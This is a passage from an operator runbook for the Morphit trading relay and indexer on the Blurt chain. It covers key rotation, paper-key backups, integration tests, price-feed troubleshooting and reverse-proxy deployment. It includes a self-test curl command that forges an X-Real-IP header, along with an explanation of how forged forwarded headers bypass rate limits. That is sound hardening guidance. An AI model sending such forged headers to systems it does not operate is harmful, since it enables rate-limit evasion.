This is a rare, high-stakes operation. Only do it when:
- An active key has been suspected compromised and you've
  rotated the active key from paper (simple case).
- An owner key itself has been suspected compromised (much
  harder — requires the recovery-account flow).

The active-key-only rotation is simpler and more common. I'll
document that; owner rotation is out of scope for this runbook
because the ceremony requires the second physical keyholder
(Blurt's recovery-account mechanism) and cannot be done alone.

### Active-key rotation (owner key is safe)

Precondition: you have the paper-backed owner key for
`@morphit-relay`, and a new paper active key you just
generated offline.

1. On an air-gapped machine, generate a new active key and
   write down its WIF + pubkey on a fresh sheet of paper.
   Burn the intermediate digital copies.

2. On the same air-gapped machine, build and sign an
   `account_update` op using the owner key:
   ```json
   [
     "account_update",
     {
       "account": "morphit-relay",
       "active": {
         "weight_threshold": 1,
         "account_auths": [],
         "key_auths": [["<new-active-pubkey>", 1]]
       },
       "memo_key": "<unchanged>",
       "json_metadata": ""
     }
   ]
   ```

3. Sneakernet the signed tx to a networked machine and
   broadcast. Verify on chain that `@morphit-relay`'s active
   authority now points to the new pubkey.

4. On the relay host, install the new key with the ops CLI:
   ```sh
   sudo morphit-ops edit-active-key
   ```
   It reads the key file's path from your config
   (`MORPHIT_RELAY_ACTIVE_KEY_FILE` in `/opt/morphit/morphit.env`;
   `/etc/morphit/relay.keystore` on a guided install) and asks for
   the new active key (not shown on screen). It **checks the key
   against the chain before anything is written**: a key that is not
   one of the account's active keys is refused, and it says which key
   you pasted instead (posting, memo, another account's). If the chain
   cannot be read, it asks whether to save the key without the check
   (default **No**, which changes nothing).

   Then it asks **Keep the same unlock passphrase?** (default **Yes**).
   It opens the current key file with the relay's sealed copy of the
   passphrase, so there is nothing to type; only when that copy is
   missing or does not open the file does it ask you for the current
   passphrase. If you choose a new passphrase, it is sealed for the
   relay in `/etc/morphit/relay_passphrase.cred`, and the Tor / I2P /
   Lokinet address key files (encrypted with the same passphrase) are
   moved to the new one. If it cannot seal it, it prints the one
   `systemd-creds encrypt … --with-key=host` command to run.

   Then it asks whether to **keep a copy of the old key file** on the
   server (default **Yes**: a copy named `<file>.bak-<number>`, next to
   it). Answer **No** when the old key was exposed: the old key is then
   overwritten (random bytes, then zeros) and no copy stays. It writes
   the new key file (keeping the old file's owner and mode, so the
   relay can read it), reads it back, and prints what to run next.

5. Restart the relay, on the relay host:
   `sudo systemctl restart morphit-relay`. There is no passphrase
   prompt; it unlocks from the sealed credential. At start, and again
   while it runs, the relay checks its key against the chain (it calls the
   key wrong only when two Blurt RPC operators agree; with only one
   configured, never). To see the result, on the relay host:

   ```sh
   sudo journalctl -u morphit-relay --since "-15min" --no-pager | grep active_key
   ```

   `active_key_matches_chain` means all is well. `active_key_not_on_chain`
   means the relay is running but signs nothing: new signups are
   refused and queued payments wait (nothing is lost; they go out once
   the key is right). The same line says what is wrong and the command
   that fixes it. The relay's `/v1/health`, asked from the server itself,
   shows the same in its `active_key` block.

6. Once the relay works with the new key, delete the copy of the old
   key file, on the relay host (the command printed its exact name):
   `sudo shred -u <file>.bak-<number>`. It holds the old key.

7. **Securely destroy the old active-key paper backup**. Shred
   or burn.

8. Update your operator journal: date, reason, new pubkey fingerprint
   (first 8 + last 4 chars of the base58 string).

### What NOT to do during rotation

- Don't generate keys on a networked machine. Ever.
- Don't email the new WIF. Don't put it on any sync service.
- Don't skip step 7. Old paper + fresh paper = two attack
  surfaces when only one is current.

---

## 9. Paper-key backup protocol

For `@morphit`, `@morphit-relay`, and `@morphit-fees` owner
keys, and for the funding account's active key:

### Creation

1. Generate on an air-gapped machine.
2. Print (not write) to paper — handwriting errors are common.
3. Include a checksum or fingerprint on the paper so the paper's
   integrity can be verified without decoding the full key.
4. Two copies minimum. Each in a physically separate location
   (e.g., your safe + a trusted agent's safe).

### Storage

- Fire-resistant safe (UL Class 350 or better).
- Not in plain view.
- Not in a safety-deposit box where the institution could be
  compelled to open it without your knowledge.

### Periodic check

- Every 6 months: verify both copies exist and are legible.
  DO NOT photograph them or bring them near any
  internet-connected device.

### Destruction

- When rotating keys, destroy the old paper within 24h of the
  rotation broadcast being confirmed on chain.
- Shred at DIN P-7 or burn. A cross-cut shredder at P-4 is
  not enough for cryptographic material.

---

## 10. Escalation

If you encounter something this runbook doesn't cover:

- Post in the Morphit Blurt community with `[OPERATOR]` in the
  title. Other operators can advise.
- For cryptography-level questions (a chain attack, an
  unexpected behavior in dblurt, etc.), the Blurt witness
  community on Discord is knowledgeable and responsive.
- For nothing is working and you need to bail out: pause the
  relay at nginx (return 503 for `/v1/account/create`) and
  post a notice on the Morphit community Blurt account. The
  indexer can run independently; users can still view the
  orderbook and chat. New signups pause gracefully.

The whole point of Morphit's architecture is that nothing is
lost when the relay is down. Take the time you need to think.

---

## 11. Running integration tests

Unit tests run without external dependencies — `npm test` works
on any developer machine. Integration tests additionally exercise
real Postgres semantics (UPSERT row locks, predicate correctness,
JSON operators, etc.) and only run when a test database is
available.

### When to run

Before any release that touches:

- Migration SQL (any `schema-v*.sql` file)
- Concurrent-path SQL (UPSERT, RETURNING, SELECT FOR UPDATE)
- Aggregations that feed into other queries in the same
  transaction (e.g. the loyalty module's SUM(bp_rewarded))
- Anything where "works on a mock client" isn't enough evidence

Concretely: all of Phase 4c (`trackVerifiedBlurtFee`), the fee
attestation handler's `COUNT(DISTINCT attestor)` logic, and any
future handler that compounds state across multiple statements.

### Prerequisites

- A Postgres 15+ instance you don't mind dropping schemas in
- The running user has `CREATE SCHEMA` and `DROP SCHEMA CASCADE`
  privileges
- No other Morphit tests pointed at the same database (each
  test suite creates its own schema, but dropping the DB while
  tests run is still destructive)

You can use a local Docker container:

```sh
docker run --rm -d --name morphit-test-pg \
  -e POSTGRES_PASSWORD=test \
  -e POSTGRES_DB=morphit_test \
  -p 5433:5432 \
  postgres:15
```

### Running

```sh
cd apps/indexer
export TEST_DATABASE_URL='postgres://postgres:test@localhost:5433/morphit_test'
npm test
```

Tests gated by the harness `INTEGRATION_ENABLED` flag will run;
the rest run as usual. Without `TEST_DATABASE_URL` set, those
suites print "skipped" and the suite still passes — the default
developer workflow stays fast.

### What to watch for

- **Schema leaks** — teardown runs in `afterAll`; if a test
  crashes before afterAll, its schema remains. Safe to manually
  clean up with `psql -c "DROP SCHEMA morphit_test_* CASCADE"`
  periodically.
- **Shared connection pool** — the harness creates one pg.Pool
  per suite. Long-running CI across many suites consumes file
  descriptors; set Postgres `max_connections` generously.
- **TEST_DATABASE_URL vs DATABASE_URL** — these are separate.
  Never point TEST_DATABASE_URL at your production database.
  The harness drops schemas by name; a misconfigured env var
  could destroy real data.

### First-run verification

The concurrent-write test in `test/integration/loyalty.test.ts`
is the canary for Phase 4c. If it passes on your database, the
UPSERT + SUM path is serializing correctly on your Postgres
installation's isolation level. If it fails with "lost writes"
or "duplicate milestones", open an issue — do not ship.

---

## 12. XMR viewkey pre-deploy check (retired)

This section previously documented a `verify-xmr-viewkey.ts`
helper script for sanity-checking a `(XMR address, view key)`
pair against a real test transaction.

**The script has been retired.**  later+ replaced view-
key-based XMR fee verification with per-payment proofs, and
A later change removed the `MORPHIT_INDEXER_XMR_FEE_VIEWKEY` env
var entirely.  No view key lives on any Morphit indexer's
box.  There is no `(address, viewkey)` pair to sanity-check
because there is no view key.

**What to do instead — verifying your XMR fee address is
correctly configured:**

1. After setting `MORPHIT_INDEXER_XMR_FEE_ADDRESS`, restart
   the indexer.
2. Query `/v1/release` and confirm the returned
   `treasury.xmr.address` matches what you configured.
3. Ask a trusted contact to send a small amount of XMR to
   your fee address and copy the payment's tx key from their
   own wallet (`get_tx_key <txid>` in monero-wallet-cli, or the
   equivalent item in any modern Monero wallet — see §40.13).
   Better: run the §40.13 self-test on that payment
   (`xmr-fee-selftest.ts --unbound`, on a laptop).
4. Submit the txid + tx key through the public Morphit UI
   the same way a real user would.  If the order verifies,
   your config is correct.

This end-to-end check exercises the exact code path users
will hit.  Misconfiguration surfaces immediately and looks
the same as a real-user error — no operator-only diagnostic
mode needed.

---

## 13. Responding to a stale BLURT/USD price feed

Under Phase 5, the indexer runs a composite BLURT/USD price
source: an outlier-rejected **median across several external
feeds** (Coingecko, CoinPaprika, CryptoCompare, and — for assets
they list — Kraken/Binance/Coinbase/OKX/Bybit and the optional
key-gated CoinCap/Messari), then `morphit_native`, then the
static floor. Values refresh every 5 minutes in the background. When
every upstream fails, the indexer keeps serving the last good
value with `stale=true`. If no upstream has ever succeeded
since boot, it falls back to the static floor
(`MORPHIT_INDEXER_PRICE_FEED_STATIC_FLOOR`). For BLURT
specifically (v1.24.11), the median of the Cexius exchange's BLURT/USDT
trades of the last 24 hours, then Blurt's own `api.blurt.blog/price_info`
feed, are a PRIMARY tier, and BLURT has no aggregator median at all (see
the v1.24.11 note below).

**Update — denomination is operator-configurable**: by
default the BLURT price echo on `/v1/listing-fee` is expressed
in USD.  Operators serving non-USD markets (or hedging against
USD erosion / petrodollar collapse) can set
`MORPHIT_INDEXER_PRICE_FEED_DENOMINATION_FIAT` to any 3-8
character uppercase ticker — `EUR`, `GBP`, `JPY`, `BRL`, `CNY`,
`INR`, `RUB`, `AED`, `XDR` (IMF Special Drawing Rights basket),
`XAU` (gold ounces, hard-currency hedge), etc.  The listing-fee
endpoint then returns a `denomination_fiat` field telling
frontends which unit the `blurt_price_fiat` and `base_fee_fiat`
values are expressed in.  This is purely a display-side change;
order matching and on-chain fees are unaffected.  See ADR-0040.

**Update — Defense F cross-instance peer disagreement
detector**: its ALERT is opt-in via `MORPHIT_INDEXER_PEER_PRICE_MONITOR_ENABLED=true`
(its sampling runs on every node since v1.21.15, see below),
and always on for a hidden-only node (v1.18.0): there the federated median
of these samples is the primary price, and with the monitor off it never had a
sample. A hidden-only node samples each peer over every hidden address it
published — I2P first, then Tor, then Lokinet — and never over clearnet.
A clearnet node asks each peer's web address first and, when that gives no
receipt, its Tor and I2P addresses (v1.21.15; never a `.loki` one). Since
v1.21.15 the SAMPLING runs on every node, whatever the switch says: on a
clearnet node whose every clearnet price source is down, the federated median
of these samples comes before your own trades' price alone (USD only, where
the chain-pinned fee bounds it). The switch still decides the ALERT on a
clearnet node; a hidden-only node always alerts.
The indexer periodically (every 30 min) queries peer
Morphit instances' `/v1/price/morphit-native/receipt` and, when the alert is
on, alerts on sustained disagreement >25% for >4 hours.  Catches the case
where YOUR indexer is reporting a different price than the rest
of the federation (operator pressured, captured, compromised,
or geographically isolated).  Requires ≥3 reachable peers in
`/v1/instances` with `last_probe_status` good/quiet; below that
the monitor degrades silently to no-alert.  Alerts surface in
`peer_price_disagreement_alert` log entries with the deviation
percentage, peer median, and your own price.  Investigation
runbook: see "Responding to a peer-price-disagreement alert"
below.  See ADR-0041.

**Update — multi-asset morphit_native (BTC + XMR added
alongside BLURT)**: when the price feed is enabled, the indexer
now creates three independent composite price sources at boot —
one per asset.  Every asset (BLURT, BTC, XMR) prices from the
same tiered design: an outlier-rejected **median across several
external feeds**, then `morphit_native`, then the static floor.
Klingex, the former BLURT-only upstream, went out of business
in 2026 and was removed; rather than fall back to a single
replacement, the external tier now averages many independent
feeds (Coingecko + CoinPaprika + CryptoCompare for every asset;
plus Kraken/Binance/Coinbase/OKX/Bybit where the asset is listed;
plus CoinLore and the key-gated CoinCap/Messari when configured).
A single provider banning us, rate-limiting us, or returning a
bad number can no longer move the published price — any feed that
returns nothing is simply dropped from the median.
Each source has its own cache and refresh schedule.  Two new
env vars set per-asset static floors:
`MORPHIT_INDEXER_PRICE_FEED_BTC_STATIC_FLOOR` (default 64700) and
`MORPHIT_INDEXER_PRICE_FEED_XMR_STATIC_FLOOR` (default 333).
The peer-price monitor now spawns one instance per asset,
so disagreement on BTC alerts separately from disagreement on
BLURT — and each asset is sampled independently from peers.
Receipt endpoint `/v1/price/morphit-native/receipt?asset=BTC`
returns a real BTC/USD derivation operators can inspect.
See ADR-0042.

**Update — `api.blurt.blog/price_info` is the PRIMARY
BLURT/USD source of truth**: for BLURT, the indexer reads Blurt's own
`api.blurt.blog/price_info` feed (configurable via
`MORPHIT_INDEXER_BLURT_PRICE_FEED_URL`, default
`https://api.blurt.blog/price_info`; set it empty to opt out) **first,
every cycle** — and whenever it returns a plausible value, that value IS
the published BLURT price, and the external CEX aggregators are not
queried that cycle. It's a self-sovereign, non-CEX source that fits
Morphit's decentralization priority. Only when the Blurt feed is down or
returns an implausible number does the indexer fall back, in order, to
the outlier-rejected median across the external aggregators (Coingecko /
CoinPaprika / CryptoCompare, plus the listed CEXes), then
`morphit_native`, then the static floor. This primary-first behavior is
BLURT-only and USD-only (the feed quotes BLURT/USD); BTC and XMR take the
onion pricenodes as their primary tier (next paragraph). If you firewall the
indexer's outbound traffic, allow `api.blurt.blog` alongside the other
price hosts. The feed appears as `blurt_price_feed` in the `morphit-ops
health` per-source list — normally the committed-source row. Effective
fallback for staleness is unchanged: when the primary and the aggregators
are all temporarily down, the indexer keeps serving the last committed
value (`stale=true`), not the static floor — the static floor only
applies at cold-start before any source has ever answered.

**v1.24.0 update — Cexius joins Blurt's feed as BLURT's primary
source.** Every cycle the indexer asks `api.blurt.blog/price_info` and
the Cexius exchange's BLURT/USDT ticker
(`https://cexius.com/api/v2/markets/BLURT-USDT/tickers`, its last trade
price; set `MORPHIT_INDEXER_CEXIUS_BASE_URL` empty to leave it out)
together. Both plausible: their midpoint is the BLURT price, shown as
`primary_avg` in the `morphit-ops health` source line, with each one's
own price on its own line (two markets a few percent apart is normal, so
no disagreement warning is shown for it; more than 50% apart, api.blurt.blog's
alone, as `blurt_price_feed`). One down or implausible: the other alone,
under its own name (`blurt_price_feed` or `cexius`). Both down: the
aggregator median, as before. USD only, like the Blurt feed (Cexius
quotes USDT). If you firewall the indexer's outbound traffic, allow
`cexius.com` too. The cross-source disagreement monitor (defense C) now
also compares the native price against a price from these primary
sources and from the BTC/XMR pricenodes; before, it compared only when
the aggregator median was serving, which on a healthy node was almost
never.

**v1.24.11 update — Hive-Engine is down: Cexius's trades first, frozen
sources out.** Hive-Engine was hacked and went down in December 2026, and
`api.blurt.blog/price_info` reads only its market and keeps its last value
when it fails, so it froze. Since v1.24.11, for BLURT:

- the indexer asks Cexius for its BLURT/USDT trades
  (`https://cexius.com/api/v2/markets/BLURT-USDT/trades`, a few pages the
  first time, then one page per refresh) and uses the median price of the
  last 24 hours (`cexius` in the `morphit-ops health` source line). No
  trade in 24 hours: no price from Cexius;
- `api.blurt.blog` is asked every refresh too, but used only when Cexius
  gives no price (`blurt_price_feed`), and never while it is **frozen**: a
  source whose reading has not changed for six hours while another's
  changed since is left out (logged as `primary_frozen`) until it moves
  again. The watch remembers each source across restarts (table
  `price_source_state`, migration v77);
- the aggregators (Coingecko, CoinPaprika, CryptoCompare, …) are no longer
  asked for BLURT; after Cexius and the feed come the federation and
  `morphit_native`, then the last good value.

`/v1/listing-fee` now says where the price came from (`blurt_price_source`)
and each primary source's last reading (`blurt_price_readings`). Nothing to
do: allow `cexius.com` if you firewall the indexer's outbound traffic (as
since v1.24.0). The check script `morphit-reputation-check-v1.sh` (section
4) prints both.

**v1.21.0 update — BTC and XMR prices, and the USD→fiat table, come from
the Haveno and Bisq pricenodes over Tor.** Every node asks the five
pricenodes in `MORPHIT_INDEXER_PRICENODE_URLS` (default: three Haveno and
two Bisq `.onion` services, the list in `packages/operator-config/src/feeSources.ts`)
for `/getAllMarketPrices`, every `MORPHIT_INDEXER_PRICE_REFRESH_INTERVAL_MS`
(5 minutes), in the background, through the indexer's own Tor SOCKS port with
a fresh circuit per request. Both answer shapes are read (Bisq quotes every
fiat per BTC and XMR in BTC; Haveno quotes every fiat per XMR and BTC in XMR),
so each node gives BTC and XMR in every fiat it quotes — any
`MORPHIT_INDEXER_PRICE_FEED_DENOMINATION_FIAT`, not only USD. A price is
taken only by **consensus of one round**: the largest group of answers
within `MORPHIT_INDEXER_PRICE_OUTLIER_TOLERANCE` (5 %) of each other must hold
at least **two** answers and **more than half** of all answers; its median is
the price, and the answers outside it are dropped as outliers. One node's
word is never enough, and a round with no consensus makes no price: the last
one is served, marked `stale` once it is older than two refresh intervals
(the `/v1/listing-fee` BTC/XMR echo then disappears), or none at all at
cold start. A redirect, an answer over 512 KB, a body that is not that
document, or a rate older than six hours (or dated more than ten minutes
ahead) does not count. A node that fails twice in a row rests for 1, 2, 4… rounds (at most
6), unless too few others are left. The USD→fiat table (the first-order
"$1-equivalent" floor) is the same round's consensus of each fiat per USD,
within 2 %. **The clearnet sources stay only as the fallback where clearnet is
allowed:** the aggregators above and Frankfurter / open.er-api /
currency-api are asked only when the pricenodes made no price — and not
while the first round after a start is still out. A zero-clearnet node has
no clearnet tier at all: BTC/XMR and FX from the pricenodes (then, for BTC
and XMR, the federation), BLURT from the federation. `morphit-ops health`
lists `pricenodes` as a source row. Set `MORPHIT_INDEXER_PRICENODE_URLS=`
(empty) to use no pricenode.

### Responding to a peer-price-disagreement alert

If you see a `peer_price_disagreement_alert` event in the
indexer logs, the peer-price monitor has detected that
your indexer's derived BLURT price has been diverging from the
peer median by more than 25% for sustained 4+ hours.  This is a
warning signal, not a hard failure — your instance keeps
serving prices as normal.

The questions to investigate, in order:

1. **Is your morphit_native fetcher healthy?** Check
   `/v1/price/morphit-native/receipt` on your instance.  Look at
   `derived_price`, `tier_used`, `contributing_traders`.  If the
   tier is unexpected (e.g. you expected Tier 1 USD-direct but
   got Tier 3 hybrid), some trader population shifted.

2. **What are peers reporting?** Pick a few from `/v1/instances`
   and hit their `/v1/price/morphit-native/receipt` directly.
   Compare their numbers and contributing-trader sets to yours.

3. **Is there genuine market dislocation?** Check Coingecko
   for BLURT/USD.  If both external sources agree
   with peers but your indexer's native fetcher disagrees, it's
   your instance.  If externals agree WITH your native price
   but disagree with peers, it's the peers (look for whether
   peers might be on a stale price-source state).

4. **Has someone manipulated your on-platform data?** This is
   the threat the alert exists for.  Check recent verified-fee
   orders for unusual patterns: new traders posting
   abnormally-priced BLURT-vs-fiat orders, large concentrated
   positions, etc.  The sybil filters should have caught
   most of this; an alert that survives the filters might mean
   a new attack pattern.

5. **Are you in a peer-poor segment?** Geographic or network-
   isolation scenarios can produce false alerts because your
   sample of "peers" is itself non-representative.  Check that
   you have ≥3 peers reachable across diverse networks (not all
   on the same hosting provider, not all on Tor only, etc.).

If the alert is a false positive (after investigation, your
price is correct and peers are wrong): the alert auto-suppresses
for 24h after firing, then re-fires if disagreement persists.
You can also temporarily set
`MORPHIT_INDEXER_PEER_PRICE_MONITOR_ENABLED=false` and restart;
this silences the alert (the sampling goes on: since v1.21.15 its samples
are the clearnet node's fallback price too) — except on a hidden-only node,
where the samples are the price itself and the alert stays on.  Re-enable once the
underlying situation resolves.

If the alert is a true positive (your indexer is wrong): pause
fee acceptance until you've identified the root cause; users
trading against bad price displays could be misled about value.
Investigate as above; possibly restart with the price feed
disabled (`MORPHIT_INDEXER_PRICE_FEED_ENABLED=false`) so your
instance falls back to the static floor while you fix things.

**Update — self-sovereign price source (morphit_native)**:
once your instance has enough on-platform trading volume, you
can flip on `MORPHIT_INDEXER_PRICE_FEED_NATIVE_ENABLED=true` to
add a new upstream slotted BETWEEN coingecko and the static
floor. The native fetcher derives BLURT/USD from real verified-
fee on-platform orders and survives external-feed outages
entirely (Coingecko rate-limits or outages, etc.). See
ADR-0039 for full design and `/v1/price/morphit-native/receipt`
for live operator-side inspection of what it's producing.
Defaults to OFF so a brand-new instance with zero trade history
doesn't try to derive from empty data.

> **Quick action:** if you just need to update the static
> floor during an outage, set `MORPHIT_INDEXER_PRICE_FEED_STATIC_FLOOR`
> in your SystemD `Environment=` directive (or wherever your
> deployment manages env vars) and restart the indexer. The
> runbook below is for when you also want to investigate why
> the upstreams are failing.

### When to investigate

- `/v1/health?verbose=1` reports `diagnostics.price.stale=true`
- `/v1/health?verbose=1` reports `diagnostics.price.source` as
  `static_floor` while `MORPHIT_INDEXER_PRICE_FEED_ENABLED=true`
  (means no price source — the primary Blurt feed, the aggregator
  median, or `morphit_native` — has succeeded since boot, so the
  indexer is falling back to
  `MORPHIT_INDEXER_PRICE_FEED_STATIC_FLOOR`)
- Log aggregator shows repeated `[price] all_upstreams_failed_serving_cache`
  or `all_upstreams_failed_no_cache_serving_floor` events from
  the indexer
- Users report fee quotes that seem out of line with live BLURT
  price

### Quick diagnosis

Query the verbose health endpoint (it answers only when `MORPHIT_INDEXER_VERBOSE_HEALTH=true` is set in the indexer's env file):

```sh
curl -s "http://localhost:8081/v1/health?verbose=1" | jq .diagnostics.price
```

Example healthy output:

```json
{
  "blurt_usd": 0.00423,
  "source": "blurt_price_feed",
  "updated_at": "2026-04-20T12:35:00.000Z",
  "stale": false
}
```

Example stale output (upstream is down, cache is aging):

```json
{
  "blurt_usd": 0.00423,
  "source": "coingecko",
  "updated_at": "2026-04-20T10:00:00.000Z",
  "stale": true
}
```

Example all-upstreams-failed-since-boot:

```json
{
  "blurt_usd": 0.002,
  "source": "static_floor",
  "updated_at": "1970-01-01T00:00:00.000Z",
  "stale": true
}
```

### What to check

1. **Is the price actually wrong?** The `static_floor` is your
   `MORPHIT_INDEXER_PRICE_FEED_STATIC_FLOOR` — if you've kept that
   reasonably close to market, stale behavior is not
   user-visible as incorrect fees.

2. **Is Coingecko reachable + not rate-limited?**
   ```sh
   curl -fsS --max-time 5 "$MORPHIT_INDEXER_COINGECKO_BASE_URL/simple/price?ids=blurt&vs_currencies=usd"
   ```
   A 429 response means you're rate-limited; the free tier
   allows ~10-30 req/min shared across all callers from your
   IP. With a 5-minute refresh this should be comfortable, but
   a shared IP (NAT, proxy) can exhaust it. The price is a
   median across many external feeds now (Klingex, the former
   BLURT primary, went out of business in 2026), so one feed
   rate-limiting or going down just drops it from the median;
   if ALL external feeds fail the indexer serves the last cached price, then
   the static floor.

3. **Has the Coingecko API shape drifted?** Our Coingecko
   fetcher tries several field names defensively, but a
   wholesale rename could surface as `unexpected_shape` log
   events. Open a bug with the current endpoint's JSON payload
   and we'll extend the parser.

### Immediate mitigation

If the feed is stale and you need the live price reflected in
listing-fee quotes **right now**, adjust
`MORPHIT_INDEXER_PRICE_FEED_STATIC_FLOOR` to match current market and
restart the indexer. The static floor becomes the served value
immediately. Revert to the live feed once the upstream is back
up — there's no penalty for overriding temporarily.

### Don't do

- Don't remove the static floor entirely. It exists so the
  indexer never hard-fails on a price lookup; without it, a
  total-upstream-outage would break fee verification entirely.
- Don't raise `MORPHIT_INDEXER_PRICE_REFRESH_INTERVAL_MS` to
  reduce traffic during an outage. The upstreams don't call
  you back when they recover — a longer interval just means
  longer staleness when they do.
- Don't switch `MORPHIT_INDEXER_PRICE_FEED_ENABLED` to `false`
  permanently "because it's simpler." The composite chain
  self-heals; static drifts from market and produces
  user-complaint fees within weeks.

### Why a stale price never fails a payment

Fee verification reads no price at all: the BLURT fee floor is
chain-pinned in the signed release (§40.3a), and every indexer
checks payments against that pin. The live price only shapes the
*displayed* fee. So during a stale episode a user who pays the
quoted fee still verifies; you may just be quoting a fee slightly
off market. Stale is a UX quality issue, not a correctness bug.
(BLURT/USD comes from Cexius's trades first, then `api.blurt.blog` while
it is not frozen, then the federation; see the v1.24.11 note above.)

---

## 14. Deployment topology requirement — apps MUST be behind a loopback proxy

The indexer and relay rate-limiters derive the client IP
from forwarded-address headers only when the immediate
socket peer is a trusted proxy: loopback (where `X-Real-IP`
wins) or, since v1.20.0, Docker's bridge pool
`172.16.0.0/12` (the BunkerWeb frontend container; only its
`X-Forwarded-For` is read) — see "Relay client IP" in §32.
This is a security property
(preventing rate-limit bypass via forged headers) and it
dictates a deployment requirement:

**The indexer and relay MUST NOT be exposed directly to
the public internet.** They MUST be reached only through
an nginx (or equivalent) reverse proxy running on the
same host.

### Why this matters

If a user can connect directly to port 8080 (the relay)
or the indexer's listen port, they can send arbitrary
`X-Real-IP` / `X-Forwarded-For` headers. Before the fix
shipped for Findings B + E (April 2026), forwarded
headers were honored unconditionally — a direct
connection could forge a fresh IP per request and bypass
the rate limiter.

The fix now discards forwarded headers from untrusted
peers. Because the default trusted set includes
`172.16.0.0/12`, the relay and indexer ports must also be
unreachable from anything on the Docker bridges except your
own frontend container (UFW allows only the BunkerWeb
network). This closes the vulnerability **only if the
deployment actually fronts the apps with a loopback
proxy**. If you deploy the apps directly on a public
port, the socket peer will be the real attacker IP and
the rate limit will work correctly — but every attacker
shares one bucket per IP, so a botnet spread across
thousands of IPs would still bypass the limiter. A
proxy-fronted deployment is what the system is designed
for.

### Verification procedure (do this during setup)

```bash
# From a machine that is NOT the app host, try to reach
# the app directly.  Replace <PORT> with the indexer's
# listen port (default 8081) when probing /v1/health, or
# the relay's listen port (default 8080) for relay
# endpoints.  Replace <host> with the server's public IP
# or hostname.
curl -v -H "X-Real-IP: 1.2.3.4" http://<host>:<PORT>/v1/health
```

Expected outcome: **connection refused or times out**.
If you get a response, the app is reachable directly
and your deployment is vulnerable. Fix by binding the
app to `127.0.0.1` only:

- Indexer: `MORPHIT_INDEXER_LISTEN_HOST=127.0.0.1`
  in the systemd service env file.
- Relay: bind `127.0.0.1:8080` in the relay config (see
  `apps/relay/src/main.ts` and its config).
- Firewall: `ufw deny 8080 && ufw deny 8081` as
  defense-in-depth against misconfiguration.

### Spot-check during operation

The reference deployment (nginx on same host, apps bound
to loopback) keeps the invariant automatically. If you
ever move nginx off-host or add a CDN in front, list the
proxy's address (the narrowest CIDR that covers it) in
`MORPHIT_RELAY_TRUSTED_PROXY_IPS` (relay) and
`MORPHIT_INDEXER_TRUSTED_PROXY_CIDRS` (indexer) — see "Relay
client IP" below. No source edit is needed. Don't skip this:
otherwise every visitor shares the proxy's rate-limit bucket.

### Recommended single-hostname layout (zero DNS for relay/indexer)

The frontend's default `MORPHIT_RELAY_ORIGIN` is `/relay` and
`MORPHIT_INDEXER_ORIGIN` is empty (same origin) — both resolve
to **same-origin paths**: the relay is reached under `/relay/`,
the indexer under `/v1/` (plus its RSS feeds under `/rss/`).
With the recommended nginx config below, your users reach
everything under one public hostname and you do NOT need
separate DNS entries for the relay or indexer.

```nginx
# Public HTTPS virtual host — the only hostname users see.
server {
    listen 443 ssl http2;
    server_name morphit.example.com;

    ssl_certificate     /etc/letsencrypt/live/morphit.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/morphit.example.com/privkey.pem;

    # Security headers: see §15 for the full CSP and other
    # headers. This block is only about routing.

    # Frontend — static files from the Morphit build output.
    root /var/www/morphit-frontend;
    index index.html;
    location / {
        try_files $uri $uri.html $uri/index.html /index.html;
    }

    # Relay — fund-spending endpoints. Proxied to loopback.
    location /relay/ {
        # Strip the /relay prefix before forwarding so the
        # relay sees /v1/account/create, not /relay/v1/...
        rewrite ^/relay/(.*)$ /$1 break;
        proxy_pass http://127.0.0.1:8080;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        # OVERWRITE, never append ($proxy_add_x_forwarded_for keeps the
        # visitor's own header) — see "Relay client IP (v1.18.0)".
        proxy_set_header X-Forwarded-For $remote_addr;
    }

    # Indexer — public API. Proxied to loopback.
    # The frontend hits the indexer at same-origin `/v1/*`
    # (e.g. `/v1/orderbook`, `/v1/instance`). The indexer serves
    # those paths as-is, so forward them unchanged — NO rewrite.
    # This block proxies ALL methods, so it also carries the
    # write proxies the browser uses instead of talking to a public
    # Blurt RPC node directly: `POST /v1/broadcast` (relays a user-
    # signed tx to the chain server-side) and `GET /v1/chain/properties`
    # (the ref-block read that precedes a broadcast). No extra config —
    # POST is handled by this same location block.
    # (`/relay/v1/*` is caught by the longer `/relay/` prefix
    # above, so it never falls into this block.) For the SSE
    # stream endpoints (`/v1/.../stream`) add the streaming +
    # connection-cap block from §24.
    location /v1/ {
        proxy_pass http://127.0.0.1:8081;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        # Operator-only per-source price-feed health (morphit-ops health)
        # is gated on X-Morphit-Local-Health, sent by the local ops-cli
        # over the bridge. Clear any client-supplied value here so a
        # public caller can never forge it.
        proxy_set_header X-Morphit-Local-Health "";
    }

    # Indexer RSS feeds. Same backend as `/v1/`, but mounted at
    # the bare `/rss/` path because feed readers expect
    # `/rss/orderbook.xml` (not `/v1/rss/...`). Without this block,
    # the RSS pill in the frontend footer and the per-trader /
    # per-asset subscribe links return 404.
    location /rss/ {
        proxy_pass http://127.0.0.1:8081;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
    }
}
```

Adjust the loopback ports to match your actual
`MORPHIT_RELAY_LISTEN_PORT` and
`MORPHIT_INDEXER_LISTEN_PORT` if they aren't 8080 / 8081.

With this layout:

- No `relay.morphit.example.com` DNS record required.
- No `indexer.morphit.example.com` DNS record required.
- `MORPHIT_RELAY_ALLOWED_ORIGINS` needs only the one public
  hostname (`https://morphit.example.com`) — see §17.
- CSP `connect-src` is covered by `'self'` (no extra hosts
  to allowlist) — see §15.

### Split topology (if you prefer distinct subdomains)

If you want the relay and indexer on their own subdomains
(e.g. to let different teams own them, or to deploy them on
different VPSes), build the frontend with overrides:

```
# In your frontend build environment:
MORPHIT_RELAY_ORIGIN=https://relay.morphit.example.com
MORPHIT_INDEXER_ORIGIN=https://indexer.morphit.example.com
```

In that case add those hostnames to your CSP `connect-src`
(see §15) and set `MORPHIT_RELAY_ALLOWED_ORIGINS` to the
frontend's origin (NOT the relay's — Origin is always the
page-loading origin). See §17 for details.

### SSE connection caps (mandatory hardening)

The indexer exposes three Server-Sent Events endpoints used by
the frontend for real-time updates:

- `/v1/orderbook/stream` — orderbook changes
- `/v1/chat/:a/:b/stream` — chat messages
- `/v1/instances/stream` — federation directory

Opening one of these streams is rate-limited like a list read
